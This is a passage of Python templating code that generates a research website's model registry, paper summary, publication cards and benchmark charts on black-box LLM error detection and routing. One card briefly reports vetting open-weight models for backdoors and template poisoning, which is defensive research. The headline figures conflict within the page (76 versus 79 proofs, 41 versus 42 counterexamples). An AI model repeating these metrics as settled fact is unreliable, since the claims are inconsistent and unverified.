            f'<p class="model-where-used"><strong>Used for:</strong> {esc(where_used)}</p>'
            f'<p class="model-role">{esc(role)}</p>'
            f'<p class="model-findings">{esc(findings)}</p>'
            f'<div class="model-card-links">{jump_btns}</div>'
            "</article>"
        )

    model_registry_block = (
        '<div id="model-registry" class="mt-24">'
        '<div class="dm-pub-head">'
        '<h3>Model Research Registry (Tested Checkpoints &amp; APIs)</h3>'
        '<div class="dm-pub-search-row">'
        '<label class="sr-only" for="models-search">Search tested models</label>'
        '<input id="models-search" class="dm-clean-search" type="search" placeholder="Search models, families, modalities, or entries...">'
        f'<span id="models-count" class="dm-quiet-count" aria-live="polite">{len(MODELS)} of {len(MODELS)} models</span>'
        "</div>"
        "</div>"
        '<div class="dm-pill-strip" role="group" aria-label="Filter models by architecture or modality">'
        '<button type="button" class="filter-pill is-active" data-model-filter="all" aria-pressed="true">All</button>'
        '<button type="button" class="filter-pill" data-model-filter="dense" aria-pressed="false">Dense Transformers</button>'
        '<button type="button" class="filter-pill" data-model-filter="ssm" aria-pressed="false">State-Space / SSM</button>'
        '<button type="button" class="filter-pill" data-model-filter="cloud" aria-pressed="false">Closed-Cloud APIs</button>'
        '<button type="button" class="filter-pill" data-model-filter="voice" aria-pressed="false">Voice &amp; Audio</button>'
        '<button type="button" class="filter-pill" data-model-filter="embeddings" aria-pressed="false">Embeddings</button>'
        '<button type="button" class="filter-pill" data-model-filter="vision" aria-pressed="false">Non-Clinical Vision</button>'
        '<button type="button" class="filter-pill" data-model-filter="earth" aria-pressed="false">Satellite &amp; Weather</button>'
        '<button type="button" class="filter-pill" data-model-filter="science" aria-pressed="false">Gov &amp; Science LMs</button>'
        '<button type="button" class="filter-pill" data-model-filter="edgeai" aria-pressed="false">TI EdgeAI ONNX</button>'
        '<button type="button" class="filter-pill" data-model-filter="lora" aria-pressed="false">LoRA Patched</button>'
        '<button type="button" class="filter-pill" data-model-filter="community" aria-pressed="false">Community</button>'
        "</div>"
        f'<div class="model-registry-grid">{"".join(model_cards_html)}</div>'
        '<div id="sec-community" class="community-callout">'
        '<div class="community-callout-copy">'
        "<h3>Open Model Tomography / Community Registry</h3>"
        "<p>5 indie Hugging Face builder checkpoints are already sealed in Entry 026 (Studentrnt, lpodina, Haifald, lalla123, prithivMLmods). Independent builders can submit public checkpoints for GEM probability-optics testing and a reproducible SHA-384 verification dossier by sending:</p>"
        '<ul class="community-spec-list">'
        "<li>Public Hugging Face model ID and architecture family (text, speech, vision, or ONNX)</li>"
        "<li>Target evaluation slice or zero-signal trap suite to verify</li>"
        "<li>Checkpoint revision hash and return email for the signed SHA-384 receipt</li>"
        "</ul>"
        "</div>"
        '<div class="cta-row">'
        f'<a class="dm-pill-white" href="mailto:{CONTACT_NICHOLAS}?subject=Nuclide%20Community%20Checkpoint%20Submission">Email Checkpoint Spec</a>'
        f'<a class="dm-outline-pill" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">GEM Pro &amp; Audit Sprints</a>'
        "</div>"
        "</div>"
        "</div>"
    )

    sec_categories = band(
        f'<span class="section-heading-row">{_gem_logo_svg(22)}<span>AI Categories &amp; Model Research Registry</span></span>',
        "Nine architecture and scientific modality classes plus Texas Instruments EdgeAI ONNX across 38 pre-registered entries (001-038, 16/16 verification bar complete) and 62 tested checkpoints. Every model card links straight to its sealed logbook entry and honest counterexamples.",
        cat_row_1 + cat_row_2 + cat_row_3 + model_registry_block,
        "categories",
    )

    # Section 2: Breakthroughs, Featured Paper & On-Site 61-Proof Reader
    lead_feature = (
        '<article class="dm-lead-split" data-reveal>'
        '<div class="dm-lead-copy">'
        '<div class="dm-lead-visual">'
        f'<img src="{esc(ctx.asset("assets/art/story-science-landscape.webp"))}" width="640" height="400" decoding="sync" alt="Bimodal Bayesian probability surface representing conformal decision boundaries on obsidian">'
        "</div>"
        '<span class="dm-lead-tag">Featured manuscript (v1.4.0)</span>'
        '<h3><a href="#sec-paper-reader">Conformal Risk Control for Black-Box LLM Routing over Static Program-Analysis Graphs</a></h3>'
        '<p class="dm-lead-dek">Unites 0.13 ms dual-pass bandpass routing, selective NO_TRADE gating, dominator-tree taint firewalls, claim min-cuts, loop-free synchronous verification, and 76 zero-residual SymPy proofs across local models, speech, vision, edge ONNX, and closed-cloud endpoints.</p>'
        '<div class="dm-lead-foot">'
        "<span>December 2026</span>"
        '<a class="dm-res-more" href="#sec-paper-reader">Read on site <span aria-hidden="true">&rsaquo;</span></a>'
        '<a class="dm-res-more" href="#sec-benchmarks">Benchmarks <span aria-hidden="true">&rsaquo;</span></a>'
        '<a class="dm-res-more" href="#sec-res-repro">Reproduce <span aria-hidden="true">&rsaquo;</span></a>'
        '<button type="button" class="dm-link-btn" data-copy-bib="paper">Copy BibTeX</button>'
        "</div>"
        "</div>"
        '<div class="dm-lead-ledger" aria-label="At-a-glance manuscript findings">'
        '<div class="dm-lead-ledger-row accent-blue">'
        "<strong>01 &middot; Error Detection Without Target Logprobs</strong>"
        "<span>Cross-architecture disagreement reaches 0.9991 AUROC on satellite imagery, 0.9688 on text, 0.9588 on speech, and 0.9475 on TI edge cameras without inspecting weights.</span>"
        "</div>"
        '<div class="dm-lead-ledger-row accent-black">'
        "<strong>02 &middot; Cross-Vendor Steering Without Weight Edits</strong>"
        "<span>Selective verification lifted five rival local architectures (81 wins, 0 losses) and two commercial cloud APIs (32 wins, 2 losses) while staying silent on half of all prompts.</span>"
        "</div>"
        '<div class="dm-lead-ledger-row accent-pink">'
        "<strong>03 &middot; Formal Proofs &amp; Multi-Turn Quarantine</strong>"
        "<span>79 SymPy symbolic proofs, 0/10 synchronous observer violations, and dominator taint firewalls cutting multi-turn snowballs by 83.3% to 100%, reproducible offline via SHA-384.</span>"
        "</div>"
        "</div>"
        "</article>"
    )

    paper_summary_table = _render_table(
        ["Empirical Pillar", "Models & Scale", "Key Verified Result"],
        [
            [("Local Hard Landslide (Entry 014)", False), ("gemma4:26b vs rival scouts (N = 300)", True), ("53.7% -> 70.7% (58:7, p = 4.27e-11, Brier -36.8%) vs 9:10 same-family control", False)],
            [("Zero-Lineage Transfer (Entries 016-017)", False), ("5 local architectures (N = 450) + 2 cloud APIs (N = 270)", True), ("81:0 local (Holm p <= 0.0015 each) and 32:2 cloud (Gemini 10:1, DeepSeek 21:1)", False)],
            [("Free-Form Non-MCQ (Entry 027)", False), ("ministral-3:8b on 50 GSM8K + 50 HumanEval", True), ("VPIN 0.9182 AUROC (GSM8K 1.0000); Risk@70% 13.0% -> 1.43%; M7 93 vs 86 placebo", False)],
            [("Cross-Modal & TI EdgeAI (Entries 025-028)", False), ("Voice ASR, Vision, 15 Gov/Sci, 18 TI ONNX", True), ("Satellite 0.9991, Voice 0.9588, TI Cls 0.9475, ProtBERT 1-Phi_4 0.9992; INT8 +25 pp", False)],
        ],
    )

    paper_reader = (
        '<details class="on-site-reader" id="sec-paper-reader">'
        "<summary>"
        "<span>On-Site Paper &amp; 76-Proof Reader: Conformal Risk Control &amp; Bicameral Synchronous LLM Systems</span>"
        '<span class="dm-drawer-meta">4-Beat Abstract &middot; 7 Operators &middot; 79 SymPy Proofs</span>'
        "</summary>"
        '<div class="on-site-reader-body">'
        "<div>"
        '<h4 class="reader-subhead">Abstract</h4>'
        '<p class="reader-abstract">Large language models, speech recognizers, and edge vision networks frequently fail silently with sharp confidence on blank sensors, fabricated entities, and multi-turn cascades, while closed APIs withhold raw weights and token logprobs. This work isolates what can and cannot be inferred externally, proving raw weight non-identifiability (Theorem 1, gamma_ID = 0) while constructing a 0.13 ms dual-pass bandpass router, BPE-invariant canonical VPIN disagreement detector, selective NO_TRADE gate, Cooper-Harvey-Kennedy dominator taint firewall, and loop-free Halbwachs 6 -&gt; 3 safety quotient. Across 62 tested checkpoints and 38 pre-registered entries sealed under SHA-384, zero-logprob cross-family routing lifts five rival local architectures 81:0 and two closed clouds 32:2 without editing target weights, cuts multi-turn snowballs 83.3% to 100%, reaches 1.0000 AUROC on open-weight backdoor vetting and base-free HF safety attestation (0.9526 item), solves abrupt PTQ flips (0.9538 AUROC, 18/19 caught) and utility-collapsed refusers (3-&gt;0 FP), holds 0.385 us p99 Core-3 C99 latency under 64 MiB DRAM load, cuts 500-cycle RRR memory error propagation fourfold (41.3%-&gt;10.0%), and hits 0.9991 on satellite imagery, 0.9688 on text, 0.9588 on speech, 0.9475 on TI edge cameras, and 0.9182 on free-form math and code, backed by 76 zero-residual SymPy proofs, the companion bicameral-llm-os preprint, and 41 public counterexamples (F1-F41).</p>'
        "</div>"
        "<div>"
        '<h4 class="reader-subhead">Core Operator Glossary (Plain English &amp; Formal Notation)</h4>'
        '<div class="reader-grid-2">'
        '<div class="reader-op-card"><strong>A_tau(p) = sum 1[p(x) &gt; tau]</strong><p>Accessible Volume: counts how many candidate answers clear a fixed craft floor tau = 0.12. One survivor means settled focus; multiple survivors flag active contention.</p></div>'
        '<div class="reader-op-card"><strong>Phi_4(p) = M_4^(1/4) = (sum p(x)^4)^(1/4)</strong><p>Quartic sharpness: measures peak concentration while staying immune to tiny tail probabilities. Single-model 1 - Phi_4 excels under honest uniform collapse (ProtBERT 0.9992 AUROC).</p></div>'
        '<div class="reader-op-card"><strong>K_band(p) = int_{tau_min}^{tau_max} phi\'(t) A_t(p) dt</strong><p>Lipschitz bandpass filtration: suppresses threshold discontinuity jump variance (F1) and removes the Shannon 0+ noise pole while capping cliche monopolies.</p></div>'
        '<div class="reader-op-card"><strong>VPIN &amp; NO_TRADE Selective Gate</strong><p>Measures cross-family disagreement across rival architectures without needing target logprobs. When families agree, NO_TRADE stays silent so correct answers pass untouched.</p></div>'
        '<div class="reader-op-card"><strong>Dominator Taint Firewall (CLR)</strong><p>Applies Cooper-Harvey-Kennedy immediate dominators to claim dependency graphs so an unsupported root claim is quarantined before poisoning downstream turns.</p></div>'
        '<div class="reader-op-card"><strong>Halbwachs C0 -&gt; C1 -&gt; C2 (pre delay)</strong><p>Loop-free synchronous reactive controller quotienting 6 states to 3 (ready, escalated, contained) with a strict one-turn pre(state) delay and 0/10 safety observer violations.</p></div>'
        "</div>"
        "</div>"
        "<div>"
        '<h4 class="reader-subhead">Key Verified Theorems (76 Zero-Residual SymPy Receipts)</h4>'
        '<div class="reader-grid-2">'
        '<div class="reader-op-card"><strong>Theorem 1 · Black-Box Non-Identifiability</strong><p>Proves gamma_ID = 0: finite or infinite black-box API queries cannot uniquely identify internal target weights, separating sample variance from structural floors (F3).</p></div>'
        '<div class="reader-op-card"><strong>Theorem 6 · Exact Sorted-Knot Quadrature</strong><p>Evaluates K_phi(p) and M_4^(1/4) exactly in O(n log n) over sorted probability knots with zero discretization bias.</p></div>'
        '<div class="reader-op-card"><strong>Theorem 9 · Capped-Tsallis KKT Bandpass</strong><p>Derives exact sparse variational policies p*(x) inside [0, tau_max] achieving 0.0% tail leak and anti-cliche plateauing.</p></div>'
        '<div class="reader-op-card"><strong>Theorem 15 &amp; P18.1-P18.3 · Disagreement &amp; Bisimulation</strong><p>Bounds cross-family Kloster-Jensen divergence D_K and proves exhaustive zero-violation bisimulation (6 -&gt; 3 states) for past-time observers O1-O4.</p></div>'
        "</div>"
        "</div>"
        "<div>"
        '<h4 class="reader-subhead">Summary Empirical Record</h4>'
        + paper_summary_table
        + "</div>"
        '<div class="cta-row">'
        '<button type="button" class="dm-pill-white" data-copy-bib="paper">Copy BibTeX</button>'
        '<a class="dm-outline-pill" href="#sec-benchmarks">Inspect All Benchmark Tables</a>'
        '<a class="dm-outline-pill" href="#ev-counterexamples">Counterexamples (41)</a>'
        '<a class="dm-outline-pill" href="#sec-res-repro">Offline SHA-384 Verification</a>'
        "</div>"
        "</div>"
        "</details>"
    )

    proof_bar = (
        '<div class="proof-bar-5" aria-label="Five-check empirical proof bar">'
        '<div class="proof-step"><strong>1. Pre-Registered</strong><span>Hypotheses and model rosters locked in git before runs.</span></div>'
        '<div class="proof-step"><strong>2. Frozen Thresholds</strong><span>Fixed tau = 0.12 and VPIN = 0.50 cutoffs across suites.</span></div>'
        '<div class="proof-step"><strong>3. Matched Controls</strong><span>Length-matched placebo and same-family negative controls.</span></div>'
        '<div class="proof-step"><strong>4. Multiple Testing</strong><span>Exact McNemar with Holm-Bonferroni FWER and BH-FDR.</span></div>'
        '<div class="proof-step"><strong>5. Counterexamples</strong><span>All 42 falsified hypotheses kept public in Ledger F1-F42.</span></div>'
        "</div>"
    )

    pillars_grid = (
        '<div class="rule3-strip">'
        '<article class="rule3-card accent-blue">'
        '<span class="rule3-kicker">Blue · Formal Verification</span>'
        "<h3>79 SymPy Proofs &amp; Halbwachs 6 -&gt; 3</h3>"
        "<p>Exact sorted-knot A_tau, Phi_4 tail-dust immunity, Capped-Tsallis K_band KKT (0.0% tail leak), and Halbwachs C0_READY -&gt; C1_ESCALATED -&gt; C2_CONTAINED bisimulation (0 violations across 10 pairs).</p>"
        "</article>"
        '<article class="rule3-card accent-black">'
        '<span class="rule3-kicker">Black · Program Graphs &amp; LoRA</span>'
        "<h3>ABLATION Graphs &amp; Mixed-F16 Patching</h3>"
        "<p>Cooper-Harvey-Kennedy immediate dominators cut multi-turn snowballs -83.3% to -100%, Edmonds-Karp min-cuts lift claim F1 0.602 -&gt; 0.881, and F16 GGUF LoRA v2 drops false abstentions 61/100 -&gt; 0/100.</p>"
        "</article>"
        '<article class="rule3-card accent-pink">'
        '<span class="rule3-kicker">Pink · Cross-Vendor &amp; Scientific</span>'
        "<h3>Steering, Speech, Vision &amp; EdgeAI</h3>"
        "<p>Cross-modal VPIN hits 0.9991 (ESA Satellite), 0.9688 (Text), 0.9588 (Voice ASR), 0.9475 (TI EdgeAI), and 0.7809 (Non-Clinical Vision), while ProtBERT 1 - Phi_4 hits 0.9992 under F25 uniform collapse.</p>"
        "</article>"
        "</div>"
    )

    feat_specs = [
        ("pink", "Entry 029 · Open-Weight Backdoor Vetting (336 Runs)", "4-Layer Fine-Tune Supply-Chain Proof", "Layer 1 caught zero-weight GGUF template poison at 0 tokens (11 CRIT, 0 FP); Tool VPIN hit 1.0000 AUROC (9/9 secret nonces); Layer 4 blocked 100% of shells (F29/F30).", "#sec-benchmarks"),
        ("blue", "Entry 028 · TI EdgeAI ONNX (18 Models)", "Edge Camera Traps & INT8 Recovery", "Cross-architecture VPIN beat native confidence on all 6 TI classifiers (0.9475 AUROC), per-channel INT8 lifted MobileNetV3 +25.0 points, and a sensor check cut RT-DETRv2 dead-camera phantoms from 26/50 to 0/50.", "#sec-benchmarks"),
        ("black", "Entry 026 · Gov, Satellite & Science (15 Models)", "Earth, Space & Protein Complementarity", "ESA Sentinel-2 VPIN reached 0.9991 AUROC, MIT AudioSet achieved 0/30 dead-mic traps via explicit Static/Silence classes, and ProtBERT 1 - Phi_4 hit 0.9992 where cross-model VPIN inverted (F25).", "#sec-benchmarks"),
    ]
    feat_cards = "".join(
        f'<article class="dm-feat-card accent-{esc(accent)}">'
        f'<span class="rule3-kicker">{esc(meta)}</span>'
        f'<h3><a href="{esc(href)}">{esc(title)}</a></h3>'
        f"<p>{esc(dek)}</p>"
        f'<div class="dm-feat-meta"><a class="dm-res-more" href="{esc(href)}">Inspect benchmarks <span aria-hidden="true">&rsaquo;</span></a></div>'
        "</article>"
        for accent, meta, title, dek, href in feat_specs
    )

    sec_breakthroughs = band(
        "Breakthroughs & Formal Guarantees",
        "Pre-registered empirical gains paired with 76 zero-residual SymPy proofs and static program-analysis claim graphs.",
        lead_feature + paper_reader + proof_bar + pillars_grid + f'<div class="dm-feat-grid mt-24">{feat_cards}</div>',
        "breakthroughs",
    )

    pub_paper_specs = [
        (
            "blue",
            "23 pp. · 19 Proofs",
            "Conformal Risk Control for Black-Box LLM Routing",
            "Detects black-box model errors without logprobs at 0.9917 AUROC and lifts five rival local families 81:0 plus two cloud APIs 32:2.",
            f"{PAPERS_HUB}/conformal-llm-routing/",
        ),
        (
            "black",
            "12 pp. · 6 Proofs",
            "Bicameral Synchronous Control & Quantization Cliffs",
            "Catches 94.7% of abrupt quantization cliffs at 0.9538 AUROC, verifies OS commands in 0.385 us on Core 3, and cuts memory error 4.1x.",
            f"{PAPERS_HUB}/bicameral-llm-os/",
        ),
        (
            "pink",
            "4 Papers · 24 Proofs",
            "Formal Verification of Bounded OS & Graphics Kernels",
            "Machine-checked lockstep verification of FlexOS, DR-DOS 3.41, Concurrent CP/M-86, and 15-bit GSX graphics with zero divergences across 1,000-op traces.",
            f"{PAPERS_HUB}/flexos-formal-verification/",
        ),
        (
            "blue",
            "2 Papers · 13 Proofs",
            "Multi-Agent Semantic Collapse & Protocol Soundness",
            "Holds multi-LLM tail leak at 0.00% over 300 rounds and lifts automated security protocol verification precision from 75.6% to 94.6%.",
            f"{PAPERS_HUB}/cluster-bandpass-kkt-semantic-collapse/",
        ),
    ]
    pub_paper_cards = "".join(
        f'<article class="dm-feat-card accent-{esc(accent)}">'
        f'<span class="rule3-kicker">{esc(meta)}</span>'
        f'<h3><a href="{esc(href)}" target="_blank" rel="noopener noreferrer">{esc(title)}</a></h3>'
        f"<p>{esc(dek)}</p>"
        f'<div class="dm-feat-meta"><a class="dm-res-more" href="{esc(href)}" target="_blank" rel="noopener noreferrer">Read paper &amp; PDF <span aria-hidden="true">&rsaquo;</span></a></div>'
        "</article>"
        for accent, meta, title, dek, href in pub_paper_specs
    )

    pub_audio_specs = [
        (
            "blue",
            "Audio Overview · Uncertainty Optics",
            "Audio: How Accessible Volume Exposes AI Uncertainty",
            "Narrated briefing explaining why large-vocabulary Shannon entropy misranks confident forecasts and how quartic sharpness stays invariant.",
        ),
        (
            "black",
            "Audio Overview · Bandpass Slating",
            "Audio: How Decoupled Math Fixes Recommendation Feeds",
            "Narrated briefing on Capped-Tsallis bandpass slating, zero tail leak, and keeping ranking diversity bounded without distorting calibration.",
        ),
        (
            "pink",
            "Audio Overview · Reactive Kernels",
            "Audio: Synchronous Programming vs. Asynchronous Reality",
            "Narrated briefing on Halbwachs reactive verification, bounded kernel control loops, and stopping runaway model loops deterministically.",
        ),
    ]
    pub_audio_cards = "".join(
        f'<article class="dm-feat-card accent-{esc(accent)}">'
        f'<span class="rule3-kicker">{esc(meta)}</span>'
        f'<h3><a href="{esc(PAPERS_HUB)}/#audio-overviews" target="_blank" rel="noopener noreferrer">{esc(title)}</a></h3>'
        f"<p>{esc(dek)}</p>"
        f'<div class="dm-feat-meta"><a class="dm-res-more" href="{esc(PAPERS_HUB)}/#audio-overviews" target="_blank" rel="noopener noreferrer">Listen on Papers Library <span aria-hidden="true">&rsaquo;</span></a></div>'
        "</article>"
        for accent, meta, title, dek in pub_audio_specs
    )

    pub_actions = (
        '<div class="cta-row mt-24">'
        f'<a class="dm-pill-white" href="{esc(PAPERS_HUB)}/" target="_blank" rel="noopener noreferrer">Browse All 47 Searchable PDFs</a>'
        f'<a class="dm-outline-pill" href="{esc(PAPERS_HUB)}/#audio-overviews" target="_blank" rel="noopener noreferrer">Listen to Audio Overviews</a>'
        '<a class="dm-outline-pill" href="#logs">Jump to 38 Sealed Studies</a>'
        "</div>"
    )

    sec_publications = band(
        "Publications Library &amp; Audio Overviews (47 Technical Papers)",
        "Every published paper, machine-checked proof suite, and narrated audio overview from Nuclide Research is searchable, citable in Google Scholar, and readable online with zero paywalls.",
        f'<div class="grid-2">{pub_paper_cards}</div><div class="rule3-strip mt-24">{pub_audio_cards}</div>{pub_actions}',
        "publications",
    )

    # Section: Benchmarks (3 Preattentive Interactive Inline SVG Charts + Tabbed Scorecards)
    chart_a = _svg_bar_chart(
        "Entry 023 Error Detection AUROC (N = 100)",
        "blue",
        "Horizontal bar chart comparing Entry 023 error detection AUROC on ministral-3:8b across Combined, TruthfulQA, and MMLU slices.",
        [("combined", "Combined N=100"), ("tqa", "TruthfulQA N=50"), ("mmlu", "MMLU N=50")],
        [
            ("GEM VPIN (0-logprob)", "#3B82F6", {"combined": (203, "0.9688"), "tqa": (202, "0.9618"), "mmlu": (205, "0.9750")}),
            ("Max-Softmax (1-p1)", "#64748B", {"combined": (182, "0.8656"), "tqa": (176, "0.8368"), "mmlu": (187, "0.8900")}),
            ("GEM 1 - Phi_4 (K=1)", "#60A5FA", {"combined": (182, "0.8651"), "tqa": (175, "0.8351"), "mmlu": (187, "0.8900")}),
            ("Anthropic P(True)", "#4B5563", {"combined": (161, "0.7654"), "tqa": (149, "0.7118"), "mmlu": (169, "0.8050")}),
            ("GEM A_tau (0.12)", "#4B5563", {"combined": (148, "0.7024"), "tqa": (145, "0.6927"), "mmlu": (149, "0.7100")}),
            ("Nature SE (K=4)", "#EC4899", {"combined": (145, "0.6917"), "tqa": (134, "0.6363"), "mmlu": (163, "0.7750")}),
            ("Self-Consist. (K=4)", "#374151", {"combined": (145, "0.6912"), "tqa": (134, "0.6398"), "mmlu": (162, "0.7700")}),
            ("0-Peer Seismograph", "#374151", {"combined": (138, "0.6587"), "tqa": (141, "0.6701"), "mmlu": (131, "0.6225")}),
        ],
        {
            "combined": "Combined N=100: GEM VPIN reaches 0.9688 AUROC (0.0537 AURC), beating Nature 2024 Semantic Entropy (0.6917) by +27.7 points and Anthropic P(True) (0.7654) by +20.3 points.",
            "tqa": "TruthfulQA N=50 (F16 myth trap): Nature SE drops to 0.6363 AUROC on shared myths, while GEM 0-Peer Seismograph (0.6701) and Cross-Family VPIN (0.9618) stay robust.",
            "mmlu": "MMLU N=50: GEM VPIN hits 0.9750 AUROC (0.0284 AURC), while single-pass 1 - Phi_4 ties Max-Softmax at 0.8900 AUROC.",
        },
    )

    chart_b = _svg_bar_chart(
        "Entry 024 & 027: SSM + Non-MCQ Free-Form",
        "black",
        "Grouped accuracy and AUROC comparison for Entry 024 Dense vs Mamba-2 SSM (N = 200) and Entry 027 untouched non-MCQ free-form GSM8K + HumanEval (N = 100).",
        [("n200", "024 N=200"), ("hard150", "024 Hard 150"), ("entry027", "027 Non-MCQ")],
        [
            ({"n200": "SSM M1 Base", "hard150": "SSM M1 Base", "entry027": "GSM8K VPIN (H27.2)"}, "#3B82F6", {"n200": (114, "54.5% (109)"), "hard150": (111, "52.7% (79)"), "entry027": (210, "1.0000*")}),
            ({"n200": "SSM M2 Placebo", "hard150": "SSM M2 Placebo", "entry027": "Combined VPIN (H27.1)"}, "#60A5FA", {"n200": (119, "56.5% (113)"), "hard150": (109, "52.0% (78)"), "entry027": (193, "0.9182*")}),
            ({"n200": "SSM M8 Two-Tier", "hard150": "SSM M8 Two-Tier", "entry027": "HumanEval VPIN (H27.3)"}, "#60A5FA", {"n200": (129, "61.5% (123)*"), "hard150": (123, "58.7% (88)"), "entry027": (179, "0.8509*")}),
            ({"n200": "SSM M7 NO_TRADE", "hard150": "SSM M7 NO_TRADE", "entry027": "Verbalized 1-P(True)"}, "#64748B", {"n200": (130, "62.0% (124)"), "hard150": (126, "60.0% (90)*"), "entry027": (180, "0.8594")}),
            ({"n200": "Dense M1 Base", "hard150": "Dense M1 Base", "entry027": "M7 NO_TRADE (86% sil)"}, "#EC4899", {"n200": (134, "64.0% (128)"), "hard150": (129, "61.3% (92)"), "entry027": (195, "93/100*")}),
            ({"n200": "Dense M2 Placebo", "hard150": "Dense M2 Placebo", "entry027": "M1 Base (ministral)"}, "#374151", {"n200": (137, "65.0% (130)"), "hard150": (122, "58.0% (87)"), "entry027": (183, "87/100")}),
            ({"n200": "Dense M7 NO_TRADE", "hard150": "Dense M7 NO_TRADE", "entry027": "M2 Placebo (re-check)"}, "#4B5563", {"n200": (140, "66.5% (133)"), "hard150": (136, "64.7% (97)*"), "entry027": (181, "86/100")}),
            ({"n200": "Dense M4 SC (K=4)", "hard150": "Dense M4 SC (K=4)", "entry027": "VPIN Risk@70% Cov"}, "#3B82F6", {"n200": (112, "53.5% (107)"), "hard150": (108, "51.3% (77)"), "entry027": (18, "1.4% (vs 13%)")}),
        ],
        {
            "n200": "Combined N=200: Mamba-2 SSM M8 (123/200) beats Length-Matched Placebo (113/200, Holm p = 0.0381) and Base (109/200, Holm p = 0.0468). LoRA v2 cut false abstentions 61/100 -> 0/100 (p < 1e-18).",
            "hard150": "Hard Facts N=150 (MMLU-Pro + ARC-C): Neutral Placebo hurts both models (92->87 Dense, 79->78 SSM), while pure M7 NO_TRADE wins on both (97/150 Dense p=0.0213; 90/150 SSM p=0.0018).",
            "entry027": "Entry 027 Non-MCQ (50 GSM8K + 50 HumanEval, Check 5/5): VPIN hits 0.9182 combined (1.0000 GSM8K, 0.8509 HumanEval, 3/4 Holm p = 0.0020) and cuts Risk@70% 13.0% -> 1.43%; M7 93/100 beats M2 Placebo 86/100 (7:0, p = 0.0156).",
        },
    )

    chart_c = _svg_bar_chart(
        "Entry 025, 026 & 028 Cross-Modal & TI EdgeAI",
        "pink",
        "Cross-modal comparison chart toggling Entry 026 Gov/Satellite/Weather/Protein optics against Entry 028 Texas Instruments EdgeAI ONNX, Entry 025 Track A Voice ASR, and Track B Non-Clinical Vision.",
        [("entry026", "026 Gov/Sci"), ("entry028", "028 TI EdgeAI"), ("tracka", "025A Voice"), ("trackb", "025B Vision"), ("whisper", "Whisper WER")],
        [
            ({"entry026": "ProtBERT 1-Phi_4", "entry028": "TI Cls VPIN (H28.1)", "tracka": "SNR 15 dB (n=10)", "trackb": "Cross-Family VPIN", "whisper": "SNR 15 dB (n=10)"}, "#3B82F6", {"entry026": (210, "0.9992"), "entry028": (199, "0.9475*"), "tracka": (11, "0.044"), "trackb": (164, "0.7809*"), "whisper": (12, "0.049 WER")}),
            ({"entry026": "EuroSAT VPIN", "entry028": "TI Det VPIN (H28.3)", "tracka": "LibriClean (n=50)", "trackb": "Same-Backbone VPIN", "whisper": "LibriClean (n=50)"}, "#60A5FA", {"entry026": (210, "0.9991*"), "entry028": (184, "0.8752*"), "tracka": (12, "0.048"), "trackb": (154, "0.7355"), "whisper": (15, "0.061 WER")}),
            ({"entry026": "ESM-2 35M 1-Phi_4", "entry028": "TI Trap JS (H28.2)", "tracka": "LibriOther (n=50)", "trackb": "PubMedCLIP VPIN", "whisper": "LibriOther (n=50)"}, "#64748B", {"entry026": (203, "0.9646"), "entry028": (178, "0.8488*"), "tracka": (18, "0.073"), "trackb": (121, "0.5741"), "whisper": (27, "0.109 WER")}),
            ({"entry026": "Chronos Noise/Spk", "entry028": "MNV3 Per-Ch INT8", "tracka": "SNR 5 dB (n=10)", "trackb": "Stamp Delta Phi_4", "whisper": "SNR 5 dB (n=10)"}, "#4B5563", {"entry026": (185, "0.8815"), "entry028": (166, "79.0% (+25pp)"), "tracka": (23, "0.093"), "trackb": (108, "0.5130 (F22)"), "whisper": (22, "0.089 WER")}),
            ({"entry026": "Weather SigLIP Err", "entry028": "YOLO26s COCO F1", "tracka": "SNR 0 dB (n=10)", "trackb": "Native 1 - Phi_4", "whisper": "SNR 0 dB (n=10)"}, "#4B5563", {"entry026": (175, "0.8310"), "entry028": (131, "0.626 (0/50)"), "tracka": (86, "0.347"), "trackb": (98, "0.4671 (F21)"), "whisper": (34, "0.137 WER")}),
            ({"entry026": "NASA SMD 1-Phi_4", "entry028": "MNV3 Per-Tens INT8", "tracka": "AMI Far-Field (40)", "trackb": "MedGemma2 Blind", "whisper": "AMI Far-Field (40)"}, "#374151", {"entry026": (170, "0.8096"), "entry028": (113, "54.0% (F26)"), "tracka": (94, "0.381"), "trackb": (192, "91.5%"), "whisper": (133, "0.540 WER")}),
            ({"entry026": "Protein VPIN (F25)", "entry028": "RT-DETRv2 Traps", "tracka": "Silence Traps (30)", "trackb": "PubMedCLIP Blind", "whisper": "Silence Traps (30)"}, "#EC4899", {"entry026": (35, "0.1668 (F25)"), "entry028": (109, "52.0%->0% Fix"), "tracka": (155, "0.628"), "trackb": (19, "9.0%"), "whisper": (198, "80.0% Phantom")}),
        ],
        {
            "entry026": "Entry 026 (15 models, 1,100 probes): Satellite VPIN hits 0.9991 (Holm p = 0.0020); ProtBERT 1 - Phi_4 hits 0.9992 while Protein VPIN inverts to 0.1668 under uniform noise collapse (F25); MIT AST achieves 0/30 traps.",
            "entry028": "Entry 028 & 028B (18 TI EdgeAI ONNX models, 4/4 Holm p = 0.0020): Cls VPIN 0.9475, Det VPIN 0.8752 (+9.72 pts), YOLO26s 0.626 F1 (0/50 traps), MobileNetV3 per-channel INT8 54.0% -> 79.0% (+25.0 pp), RT-DETRv2 traps 52% -> 0%.",
            "tracka": "Track A Voice ASR (N=200): Audio VPIN climbs 0.044 (15 dB) -> 0.628 (silence traps); 0.9588 AUROC overall, 1.0000 on traps, 3/3 Holm p = 0.0015.",
            "trackb": "Track B Non-Clinical Vision (N=200, clinical_action_authorized=False): Cross-Family Vision VPIN hits 0.7809 AUROC (Holm p = 0.0020) vs 0.4671 native 1 - Phi_4 (F21); PubMedCLIP limits blind guesses to 9.0% vs MedGemma 91.5%.",
            "whisper": "faster-whisper-base.en holds low 0 dB WER (0.137) via language priors, yet fabricates 'You' on 24/30 (80.0%) silence/hum traps (F19: single-model 1 - Phi_4 inverted to 0.2107 AUROC).",
        },
    )

    chart_deck = f'<div class="bench-chart-grid">{chart_a}{chart_b}{chart_c}</div>'

    entry025_voice_table = _render_table(
        ["Entry 025 Track A Slice / Detector (N = 200)", "Measured Result", "Statistical Verification & Honest Boundary"],
        [
            [("Cross-Arch Audio VPIN (All 200 clips)", False), ("0.9588 AUROC | 0.0722 AURC", True), ("Holm FWER p = 0.001499 (beats neg_logprob 0.8890 & 1 - Phi_4 0.6226)", False)],
            [("Speech High-WER Detection (n = 170, WER > 0.25)", False), ("0.9321 AUROC | 0.0472 AURC", True), ("Holm FWER p = 0.001499; single-model 1 - Phi_4 0.8871", False)],
